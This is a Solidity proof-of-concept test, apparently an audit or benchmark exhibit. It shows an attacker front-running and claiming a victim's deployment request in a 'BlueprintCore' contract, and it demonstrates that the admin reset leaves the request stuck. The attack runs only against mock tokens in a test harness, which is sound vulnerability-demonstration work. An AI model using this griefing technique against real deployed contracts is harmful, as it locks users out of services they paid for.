// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_108_L10_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        _setupPayment();

        address victimA = address(0xB0B);
        address victimB = address(0xCAFE);
        address attacker = address(0xA77AC);
        _victim(victimA);
        _victim(victimB);
        _attacker(attacker);

        _fundAndApprove(victimA);
        _fundAndApprove(victimB);

        bytes32 projectA = keccak256("projectA");
        bytes32 projectB = keccak256("projectB");

        bytes32 requestA = _createAgent(victimA, projectA);
        bytes32 requestB = _createAgent(victimB, projectB);

        // Probe 1: legitimate worker claims victim A's request -> succeeds
        vm.prank(workerAddress);
        (bool okBefore,) = _probe(
            "claimDeploymentRequest",
            address(blueprint),
            abi.encodeWithSelector(BlueprintCore.submitDeploymentRequest.selector, projectA, requestA)
        );
        assertTrue(okBefore, "legit claim before attack should succeed");

        // Attack: attacker claims victim B's request and never fulfills it
        vm.prank(attacker);
        blueprint.submitDeploymentRequest(projectB, requestB);

        // Admin attempts remediation via the only reset function
        blueprint.resetAgentCreationStatus(victimB, 0);

        // Reset does not clear the stuck deployment request status or worker
        (uint8 status, address deployWorker) = _requestStatus(requestB);
        assertEq(status, 2, "status remains Pickup");
        assertEq(deployWorker, attacker, "deployWorker remains attacker");

        // Probe 2: legitimate worker cannot claim victim B's request anymore
        vm.prank(workerAddress);
        (bool okAfter,) = _probe(
            "claimDeploymentRequest",
            address(blueprint),
            abi.encodeWithSelector(BlueprintCore.submitDeploymentRequest.selector, projectB, requestB)
        );
        assertFalse(okAfter, "legit claim after attack should revert");
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _fundAndApprove(address user) private {
        mockToken.mint(user, 1000e18);
        vm.prank(user);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createAgent(address user, bytes32 projectId) private returns (bytes32) {
        vm.prank(user);
        return blueprint.createAgentWithToken(
            projectId, "base64Proposal", address(0), "serverURL", address(mockToken)
        );
    }

    function _requestStatus(bytes32 requestID) private view returns (uint8, address) {
        (bool ok, bytes memory data) = address(blueprint).staticcall(
            abi.encodeWithSignature("requestDeploymentStatus(bytes32)", requestID)
        );
        require(ok, "status query failed");
        return abi.decode(data, (uint8, address));
    }
}
